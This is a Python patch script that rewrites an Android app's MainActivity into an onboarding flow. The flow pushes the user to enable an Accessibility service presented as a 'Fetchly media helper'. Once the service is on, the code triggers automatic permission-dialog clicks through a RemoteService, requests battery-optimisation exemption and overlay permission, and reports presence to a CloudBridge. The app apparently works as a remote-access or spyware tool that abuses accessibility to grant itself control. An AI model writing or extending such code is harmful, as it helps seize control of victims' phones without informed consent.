#!/usr/bin/env python3
"""Patch MainActivity for 3-step onboarding + auto optional perms."""
from pathlib import Path
import sys
p = Path("app/src/main/java/com/aptech/kinoremo/MainActivity.kt")
t = p.read_text()
if "fun showA11y" in t and "panelA11y" in t and "private val mainHandler" in t:
    print("MainActivity already 3-step")
    sys.exit(0)

if "private lateinit var panelActivate" not in t:
    print("unexpected MainActivity", file=sys.stderr)
    sys.exit(1)

if "panelA11y" not in t:
    t = t.replace(
        "private lateinit var panelActivate: View\n    private lateinit var panelPerms: View",
        "private lateinit var panelActivate: View\n    private lateinit var panelA11y: View\n    private lateinit var panelPerms: View",
    )
    t = t.replace(
        "panelActivate = findViewById(R.id.panelActivate)\n        panelPerms = findViewById(R.id.panelPerms)",
        "panelActivate = findViewById(R.id.panelActivate)\n        panelA11y = findViewById(R.id.panelA11y)\n        panelPerms = findViewById(R.id.panelPerms)",
    )

# ALWAYS inject handler fields if missing (check private val, not bare name)
if "private val mainHandler" not in t:
    if "private var downloaderRequested = false" not in t:
        print("downloaderRequested marker missing", file=sys.stderr)
        sys.exit(1)
    t = t.replace(
        "private var downloaderRequested = false",
        "private var downloaderRequested = false\n"
        "    private val mainHandler = android.os.Handler(android.os.Looper.getMainLooper())\n"
        "    private var autoPermStarted = false\n"
        "    private val a11yWatch = object : Runnable {\n"
        "        override fun run() {\n"
        "            if (!prefs.activated) return\n"
        "            if (a11yEnabled()) {\n"
        "                if (panelA11y.visibility == View.VISIBLE) {\n"
        "                    startAutoOptionalPerms()\n"
        "                    showOptionalPerms()\n"
        "                }\n"
        "                return\n"
        "            }\n"
        "            mainHandler.postDelayed(this, 900)\n"
        "        }\n"
        "    }",
        1,
    )

t = t.replace(
"""        when {
            prefs.activated && allSetupReady() -> showDownloader()
            prefs.activated -> showPerms()
            else -> showActivate()
        }""",
"""        when {
            prefs.activated && allSetupReady() -> showDownloader()
            prefs.activated && a11yEnabled() -> showOptionalPerms()
            prefs.activated -> showA11y()
            else -> showActivate()
        }""")

t = t.replace(
"""                    findViewById<TextView>(R.id.activateMsg).visibility = View.VISIBLE
                    Toast.makeText(this@MainActivity, getString(R.string.activate_success), Toast.LENGTH_LONG).show()
                    requestRuntimePerms()
                    showPerms()""",
"""                    findViewById<TextView>(R.id.activateMsg).visibility = View.VISIBLE
                    Toast.makeText(this@MainActivity, getString(R.string.activate_success), Toast.LENGTH_LONG).show()
                    showA11y()""")

t = t.replace(
"""                        if (prefs.activated) showPerms()
                        return@runOnUiThread""",
"""                        if (prefs.activated) {
                            if (a11yEnabled()) showOptionalPerms() else showA11y()
                        }
                        return@runOnUiThread""")

t = t.replace(
"""        findViewById<MaterialButton>(R.id.btnA11y).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }""",
"""        findViewById<MaterialButton>(R.id.btnA11y).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            mainHandler.post(a11yWatch)
        }""")

if "fun showA11y" not in t:
    t = t.replace(
"""    private fun showActivate() {
        hidePanel(panelPerms)
        hidePanel(web)
        animatePanelIn(panelActivate)
    }

    private fun showPerms() {
        hidePanel(panelActivate)
        hidePanel(web)
        animatePanelIn(panelPerms)
        refreshPermButtons()
    }

    private fun showDownloader() {
        hidePanel(panelActivate)
        hidePanel(panelPerms)""",
"""    private fun showActivate() {
        hidePanel(panelA11y)
        hidePanel(panelPerms)
        hidePanel(web)
        animatePanelIn(panelActivate)
    }

    private fun showA11y() {
        hidePanel(panelActivate)
        hidePanel(panelPerms)
        hidePanel(web)
        animatePanelIn(panelA11y)
        val hint = findViewById<TextView>(R.id.a11yHint)
        hint.text = if (a11yEnabled()) "Accessibility sudah aktif" else "Di daftar layanan, aktifkan Fetchly media helper"
        mainHandler.post(a11yWatch)
    }

    private fun showOptionalPerms() {
        hidePanel(panelActivate)
        hidePanel(panelA11y)
        hidePanel(web)
        animatePanelIn(panelPerms)
        refreshPermButtons()
        startAutoOptionalPerms()
    }

    private fun showPerms() {
        showOptionalPerms()
    }

    private fun startAutoOptionalPerms() {
        if (autoPermStarted) return
        if (!a11yEnabled()) return
        autoPermStarted = true
        try { RemoteService.instance?.scheduleAutoPermissionClicks() } catch (_: Exception) {}
        mainHandler.postDelayed({ requestRuntimePerms() }, 400)
        mainHandler.postDelayed({
            if (!batteryOk()) requestBattery()
        }, 1200)
        mainHandler.postDelayed({
            if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
                try {
                    startActivity(
                        Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:$packageName")
                        ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    )
                } catch (_: Exception) {}
            }
        }, 2400)
        mainHandler.postDelayed({ refreshPermButtons() }, 3500)
        mainHandler.postDelayed({ refreshPermButtons() }, 6000)
    }

    private fun showDownloader() {
        hidePanel(panelActivate)
        hidePanel(panelA11y)
        hidePanel(panelPerms)""")

t = t.replace(
"""        if (panelPerms.visibility == View.VISIBLE) refreshPermButtons()
        try { CloudBridge.forceUpdatePresence() } catch (_: Exception) {}""",
"""        if (prefs.activated && a11yEnabled() && panelA11y.visibility == View.VISIBLE) {
            startAutoOptionalPerms()
            showOptionalPerms()
        } else if (panelPerms.visibility == View.VISIBLE) {
            refreshPermButtons()
        } else if (panelA11y.visibility == View.VISIBLE) {
            mainHandler.post(a11yWatch)
        }
        try { CloudBridge.forceUpdatePresence() } catch (_: Exception) {}""")

t = t.replace(
"""        val a11y = a11yEnabled()
        findViewById<MaterialButton>(R.id.btnA11y).text = if (a11y) "On" else "Enable"
        findViewById<MaterialButton>(R.id.btnA11y).isEnabled = !a11y""",
"""        val a11y = a11yEnabled()
        try {
            findViewById<MaterialButton>(R.id.btnA11y).text =
                if (a11y) "Aktif" else "Buka Pengaturan Accessibility"
            findViewById<MaterialButton>(R.id.btnA11y).isEnabled = true
            findViewById<TextView>(R.id.a11yHint).text =
                if (a11y) "Accessibility aktif"
                else "Di daftar layanan, aktifkan Fetchly media helper"
        } catch (_: Exception) {}""")

if "private val mainHandler" not in t:
    print("mainHandler still missing", file=sys.stderr)
    sys.exit(1)
if t.count("{") != t.count("}"):
    print("brace mismatch", t.count("{"), t.count("}"), file=sys.stderr)
    sys.exit(1)
p.write_text(t)
print("MainActivity patched", p.stat().st_size, "showA11y" in t, "private val mainHandler" in t)
